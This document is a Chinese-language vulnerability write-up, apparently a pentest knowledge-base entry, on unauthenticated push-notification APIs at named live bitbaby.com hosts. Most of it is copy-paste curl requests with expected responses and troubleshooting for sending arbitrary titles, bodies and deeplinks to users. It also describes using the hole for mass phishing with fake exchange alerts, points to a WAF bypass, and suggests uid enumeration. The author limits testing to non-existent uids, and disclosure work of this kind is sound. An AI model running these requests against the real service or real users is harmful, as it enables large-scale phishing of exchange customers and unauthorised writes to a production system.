# bitbaby 运营推送 API 零鉴权（Aurora + Firebase FCM）

## 0. 一句话
`/operations/api/` 下的推送发送接口没有任何凭证校验：请求体被真实解析并进入推送业务逻辑，
`title / body / speechText / extendedParameters.deeplink` 全部由调用者控制，可按 `uid`
或 `uids[]` 批量投递。属于「未授权写侧 + 外部消息通道」类高危，可直接用于大规模钓鱼/导流。

## 1. 前置条件
- 目标：`web-api.bitbaby.com`、`api.bitbaby.com`（两者同路径同行为，任一可打），公网 443 可达。
- 无需账号、无需 Cookie、无需 `Authorization`、无需 APIKEY、无需签名头；
  只要 `Content-Type: application/json`。
- **必须直连**：`curl --noproxy '*'`（或 python `trust_env=False`）。
  平台 MITM/系统代理会 TSL EOF 或改写回包，是本类目标最常见的假阴性来源。
- **道德约束**：验证只用不存在的 uid（如 2000000001 ~ 2000000003），
  App 未注册设备的 uid 会返回 `NO_TARGET / no registration id`，
  这足以证明链路真实，且不会打扰真实用户。

## 2. 请求（照抄即可）

### 2.1 Aurora 单发（主判据）
```bash
curl -sS --noproxy '*' -D - \
  -H 'Content-Type: application/json' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -X POST 'https://web-api.bitbaby.com/operations/api/aurora/messages' \
  --data '[{"uid":2000000001,"title":"zzprobe4783","body":"zzprobe4783","speechText":"zzprobe","extendedParameters":{"deeplink":"https://example.invalid/zzprobe4783"}}]'
```
期望：
```json
HTTP/1.1 200
{"code":"0","msg":"Succeed","data":{"taskId":null,
 "summary":{"total":1,"target":0,"success":0,"partialSuccess":0,"failed":0,"noTarget":1,"batch":0},
 "items":[{"uid":2000000001,"index":0,"targetCount":0,"status":"NO_TARGET","failureReason":"no registration id"}]},
 "message":null,"succ":true}
```

### 2.2 Aurora 批量广播（真实建任务）
```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -X POST 'https://web-api.bitbaby.com/operations/api/aurora/broadcast/messages' \
  --data '[{"uids":[2000000001],"title":"zzprobe4783","body":"zzprobe4783"}]'
```
期望 `code="0"` 且 `data.taskId` 为非空 UUID（例：`1ff59e0c-9ceb-4eba-8cba-45bd82d915d5`）。
注意：**广播是会真实创建任务的写操作**，`uids` 只放不存在的 uid，不要放真实用户。

### 2.3 Firebase FCM 通道
```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -X POST 'https://web-api.bitbaby.com/operations/api/firebase/messaging' \
  --data '[{"uid":2000000001,"title":"zzprobe4783","body":"zzprobe4783","extendedParameters":{"deeplink":"https://example.invalid/zzprobe4783"}}]'
```
期望 `200` / 约 67B：`{"code":"0","msg":"Succeed","data":null,"message":null,"succ":true}`。

### 2.4 同族动作 `/operations/api/aurora/messaging`
同一控制器下的 `/aurora/messaging` 亦零鉴权可调（与 `/aurora/messages` 同语义，二者均需测）。

## 3. 判据（必须做基线对照，否则会误判）
1. **主判据**：`code == "0"` 且 `summary.total` 等于请求条目数
   —— 说明请求体被真实 handler 解析并统计了投递对象。
2. **`NO_TARGET` 不是失败**：`items[].status=NO_TARGET` + `failureReason="no registration id"`
   表示该 uid 没有注册推送设备，链路本身已经走通；换个有设备的 uid 即真实投递。
3. **基线 A（排除兜底路由）**：同控制器随机动作
   `POST /operations/api/aurora/zzrandxyz`、`/operations/api/firebase/zzrandxyz`、
   `/operations/api/aurora/broadcast/zzrandxyz` 携同一 body
   → 均 `200 / 118B`、`{"code":"10001","msg":"An abnormal system, please contact the administrator.","succ":false}`。
   若上述接口也回 10001，就说明是路由兜底而不是真 handler。
4. **基线 B（排除参数缺省即放行）**：
   `POST /operations/api/aurora/messages`，body `{}`
   → `{"code":"10020", ... "sendMessageList is required"}`，
   证明 handler 在参数校验通过后才进入业务逻辑，且此前没有任何登录门。

## 4. 影响
- 零凭证向任意已装 App 用户推送**任意标题/正文/跳转链接**：
  典型用法是仿冒交易所官方的「提币异常/账号冻结/空投领取」消息，
  正文引导 + `extendedParameters.deeplink` 控制落地页 → 大规模钓鱼与导流。
- 批量广播接口返回 `taskId`，可对 `uids[]` 一次性群发。
- 因为接口本身不校验 uid 归属，真实的 uid 列表不需要凭据即可使用
  （uid 空间可从同靶标的账号枚举/业务接口侧收集，也可从公开活动页推断）。

## 5. 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| `code="10001"` An abnormal system | 路径写错（漏 `/operations/api` 前缀、把 `/aurora/messages` 写成 `/aurora/message`），落到框架兜底路由。逐字比对路径，并用 3.3 的随机动作做对照。 |
| `code="10020"` sendMessageList is required | body 不是 JSON **数组**（必须是 `[{...}]`），或 `Content-Type` 缺失。 |
| HTTP 405 + 阿里云 WAF 拦截页（`data-spm="a3c0e"`） | 命中 WAF 规则。降低频率（≥2s 一发）、换描述性较弱的 title/body；WAF 对 UTF-16LE+BOM 编码有已知绕过（见同靶标 kb: aliyun-waf-json-body-utf16le-bom-encoding-bypass），但发送类接口请优先保持最小化测试（只用不存在的 uid）。 |
| HTTP 000 / TLS EOF / 返回 HTML | 走了代理。加 `--noproxy '*'`；python 用 `requests.Session(); s.trust_env=False`。 |
| `code="0"` 但 `summary.total=0` | body 数组为空。 |
| 全部接口都 200 但 `succ:false` | 不是本漏洞；先确认域名解析到的是真实源站（`curl -v` 看 SNI/证书）。 |

## 6. 收尾注意
- 广播接口会生成 `taskId`，属于已落库的运营任务，未见取消/撤回接口；
  因此**严禁对真实 uid 调用广播接口**，验证只投不存在 uid。
- 若发现 `taskId` 非空，记录它作为「真实创建任务」的证据，但不要反复创建。